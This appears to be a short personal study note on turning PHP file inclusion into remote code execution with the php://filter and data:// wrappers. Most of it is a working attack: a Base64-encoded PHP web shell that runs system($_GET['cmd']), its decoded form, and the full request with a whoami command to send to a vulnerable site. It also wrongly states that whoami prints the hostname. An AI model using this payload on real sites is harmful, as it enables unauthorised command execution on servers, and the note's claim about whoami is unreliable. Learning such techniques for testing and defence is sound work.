
# How can php wrappers be used to run code on a remote machine?

> [[File Inclusion in PHP wrappers]] refer to this for extra information on PHP wrappers.

Attackers use the `php://filter` which allows to convert encoded payloads (Base64, etc.) to be decoded in line.

For example:

```php
php://filter/convert.base64-decode/resource=data://plain/text,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ZWNobyAnU2hlbGwgZG9uZSAhJzsgPz4+ 
```

Here the payload `PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ZWNobyAnU2hlbGwgZG9uZSAhJzsgPz4+` is actually 

```php
<?php system($_GET['cmd']); echo 'Shell done'; ?>
```

encoded in [Base64](https://en.wikipedia.org/wiki/Base64)

---

# Final request that will be sent to the website

```php
php://filter/convert.base64-decode/resource=data://plain/text,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ZWNobyAnU2hlbGwgZG9uZSAhJzsgPz4+&cmd=whoami
```

`whoami` command outputs the hostname of the machine.